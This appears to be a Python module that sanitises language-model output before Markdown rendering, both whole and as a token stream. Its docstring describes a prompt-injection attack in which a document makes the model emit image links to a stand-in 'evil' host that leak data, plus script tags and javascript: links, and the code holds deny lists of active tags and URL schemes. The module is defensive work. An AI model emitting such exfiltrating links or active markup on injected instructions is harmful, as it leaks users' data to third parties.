"""Output hardening for model text rendered as Markdown.

A prompt-injected document can make the model emit constructs that act on the reader's browser:

* ``![x](https://evil/?q=...)`` or ``<img src=...>``: rendering sends data to a third party;
* raw ``<script>``, ``<iframe>``, ``<form>`` ... elements;
* ``[click](javascript:...)`` links and ``<javascript:...>`` autolinks.

Images are removed outright; the other constructs are neutralised (tags are escaped so they show as
text, dangerous link targets are dropped). ``sanitize_stream`` applies the same rules to a token
stream: anything that *could still turn into* one of these constructs is held back until it is
resolved, so the result never depends on where the model's tokens happened to be split.

This is defence in depth for Markdown renderers, not a complete HTML sanitiser: a client that
renders model output as raw HTML must still sanitise it itself.
"""

from __future__ import annotations

import re
from collections.abc import Iterable, Iterator

_IMAGE = re.compile(r"!\[([^\]]*)\](?:\([^)]*\)|\[[^\]]*\])")
_HTML_IMG = re.compile(r"<img\b[^>]*>?", re.IGNORECASE)

_BAD_SCHEMES = frozenset({"javascript", "vbscript", "data", "file"})
_SCHEME = "|".join(sorted(_BAD_SCHEMES))
_BAD_DESTINATION = re.compile(rf"\]\(\s*<?\s*(?:{_SCHEME})\s*:[^)\n]*\)", re.IGNORECASE)
_BAD_AUTOLINK = re.compile(rf"<\s*(?:{_SCHEME})\s*:[^>\s]*>", re.IGNORECASE)
_BAD_DEFINITION = re.compile(rf"^[ \t]{{0,3}}\[[^\]\n]+\]:[ \t]*<?(?:{_SCHEME})\s*:.*$", re.IGNORECASE | re.MULTILINE)

# Elements that execute, load resources, or capture input. (<a> is not listed: Markdown links are
# indistinguishable from legitimate ones, and the prompt already forbids raw HTML.)
_ACTIVE_TAGS = frozenset({
    "script", "iframe", "frame", "frameset", "object", "embed", "applet", "style", "link", "meta",
    "base", "form", "input", "button", "textarea", "select", "svg", "math", "video", "audio",
    "source", "track", "template", "noscript", "portal", "dialog", "picture",
})
_TAG = re.compile(r"<(/?)([A-Za-z][A-Za-z0-9-]*)")
_COMMENT_OR_PI = re.compile(r"<(?=[!?])")

_RISK = re.compile(r"!\[|\]\(|<")
_TAG_NAME = re.compile(r"</?([A-Za-z][A-Za-z0-9-]*)")
_MAX_HOLD = 4096


def strip_markdown_images(text: str) -> str:
    text = _IMAGE.sub(lambda m: m.group(1) or "[image removed]", text)
    return _HTML_IMG.sub("", text)


def sanitize_markdown(text: str) -> str:
    """Remove images and neutralise active HTML and dangerous link targets. Idempotent."""
    text = strip_markdown_images(text)
    text = _BAD_AUTOLINK.sub("", text)
    text = _BAD_DESTINATION.sub("]", text)
    text = _BAD_DEFINITION.sub("", text)
    text = _COMMENT_OR_PI.sub("&lt;", text)
    return _TAG.sub(
        lambda m: f"&lt;{m.group(1)}{m.group(2)}" if m.group(2).lower() in _ACTIVE_TAGS else m.group(0), text
    )


def _split_safe(buffer: str) -> tuple[str, str]:
    """Split into (text that can be emitted, text held back because it may become a risky construct)."""
    pos = 0
    while True:
        found = _RISK.search(buffer, pos)
        if found is None:
            if len(buffer) > pos and buffer[-1] in "!]":  # may be the first half of "![" or "]("
                return buffer[:-1], buffer[-1]
            return buffer, ""
        start, marker = found.start(), found.group()
        tail = buffer[start:]
        if marker == "![":
            image = _IMAGE.match(buffer, start)
            if image:
                pos = image.end()
                continue
        elif marker == "](":
            end = re.search(r"[)\n]", tail)
            if end:
                pos = start + end.end()
                continue
        elif tail not in ("<", "</"):
            if tail[1] in "!?":  # comment / processing instruction: "<!" is a complete marker
                pos = start + 2
                continue
            name = _TAG_NAME.match(tail)
            if name is None:
                pos = start + 1
                continue
            if name.end() < len(tail):  # the name is complete
                lowered = name.group(1).lower()
                if lowered == "img" or (lowered in _BAD_SCHEMES and tail[name.end()] == ":"):
                    close = re.search(r"[>\s]" if lowered != "img" else r">", tail)
                    if close:
                        pos = start + close.end()
                        continue
                else:
                    pos = start + 1
                    continue
        # Unresolved: hold it back. If it grows past the limit, break the construct instead of emitting it.
        if len(tail) > _MAX_HOLD:
            broken = {"![": "[", "](": "] (", "<": "&lt;"}[marker]
            return buffer[:start] + broken, tail[len(marker):]
        return buffer[:start], tail


def sanitize_stream(chunks: Iterable[str]) -> Iterator[str]:
    """Wrap a token stream so risky syntax never reaches the UI, even when split across tokens."""
    buffer = ""
    for chunk in chunks:
        buffer += chunk
        safe, buffer = _split_safe(buffer)
        if safe:
            yield sanitize_markdown(safe)
    if buffer:
        yield sanitize_markdown(buffer)
